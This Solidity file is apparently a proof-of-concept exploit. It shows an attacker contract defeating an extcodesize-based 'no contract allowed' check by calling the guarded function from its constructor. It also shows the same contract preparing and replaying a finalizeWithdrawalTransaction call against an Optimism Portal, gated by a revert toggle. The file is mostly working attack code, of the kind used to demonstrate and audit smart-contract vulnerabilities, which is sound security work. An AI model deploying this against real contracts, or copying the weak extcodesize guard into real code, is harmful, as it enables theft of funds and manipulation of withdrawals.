// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

struct WithdrawalTransaction {
   uint256 nonce;
   address sender;
   address target;
   uint256 value;
   uint256 gasLimit;
   bytes data;
}


interface IOptimismPortal {
   function finalizeWithdrawalTransaction(WithdrawalTransaction memory _tx)
       external;
}
  
contract ZeroAddress {
    
    function isContract(address account) public view returns (bool) {
        // This method relies on extcodesize, which returns 0 for contracts in
        // construction, since the code is only stored at the end of the
        // constructor execution.
        uint256 size;
        assembly {
            size := extcodesize(account)
        }
        return size > 0;
    }

    bool public pwned = false;

    function protected() external {
        require(!isContract(msg.sender), "no contract allowed");
        pwned = true;
    }
}
contract AttackContract {
   bool public donotRevert;
   bytes metaData;
   address optimismPortalAddress;
   bool public isContract;
   address public addr;

   constructor(address _optimismPortal, address _zeroaddress) {
       optimismPortalAddress = _optimismPortal;
       addr = address(this);
		 isContract = ZeroAddress(_zeroaddress).isContract(msg.sender);
        // This will work
        ZeroAddress (_zeroaddress).protected();
   }

   function enableRevert() public {
       donotRevert = true;
   }

   function setMetaData(WithdrawalTransaction memory _tx) public {
       metaData = abi.encodeWithSelector(
           IOptimismPortal.finalizeWithdrawalTransaction.selector,
           _tx
       );
   }

   function attack() public {
       if (!donotRevert) {
           revert();
       } else {
           optimismPortalAddress.call(metaData);
       }
   }
}